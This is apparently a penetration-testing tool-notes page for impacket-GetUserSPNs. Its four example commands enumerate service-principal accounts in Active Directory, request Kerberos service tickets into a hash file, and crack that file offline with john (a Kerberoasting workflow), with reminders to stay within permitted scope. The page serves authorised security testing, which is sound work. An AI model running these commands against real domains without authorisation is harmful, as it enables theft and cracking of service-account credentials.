# impacket-GetUserSPNs

[← Prev: impacket-GetNPUsers](../impacket-GetNPUsers/01-tool-notes.md) · [↑ Active Directory](../README.md) · [All tool categories](../../README.md) · [Next: impacket-psexec →](../impacket-psexec/01-tool-notes.md)

Category: ad

MANPAGE: NONE

Manual lookup: no local man page is expected; inspect the installed --help and the upstream documentation below.

Upstream documentation: [https://github.com/fortra/impacket/blob/master/examples/GetUserSPNs.py](https://github.com/fortra/impacket/blob/master/examples/GetUserSPNs.py)

Canonical workflow: see [the command index](../../../04-command-index.md) and its stage sheet. Set TARGET, HOSTDIR, and other values from the in-scope host first.

## Common examples

```bash
# Query SPN-bearing accounts; request ticket material only when justified and permitted.
impacket-GetUserSPNs -h
# Enumerate SPN-bearing accounts with one known account; check installed help for prompt behavior.
impacket-GetUserSPNs "$DOMAIN/$USER" -dc-ip "$DC"
# Request service tickets only where the objective and current rules permit it.
impacket-GetUserSPNs -dc-ip "$DC" -request -outputfile "$HOSTDIR/02-enumeration/credentials/kerberoast-hashes.txt" "$DOMAIN/$USER"
# Offline review is a separate step; protect the ticket material like a password.
john --wordlist="$PASSWORD_LIST" "$HOSTDIR/02-enumeration/credentials/kerberoast-hashes.txt"
```

Record account context, whether SPNs were returned, output path, and next hypothesis. Service tickets are sensitive authentication material: keep them private and out of reports. Ticket requests and offline analysis are separate steps; follow the current rules and objective.

[← Prev: impacket-GetNPUsers](../impacket-GetNPUsers/01-tool-notes.md) · [↑ Active Directory](../README.md) · [All tool categories](../../README.md) · [Next: impacket-psexec →](../impacket-psexec/01-tool-notes.md)
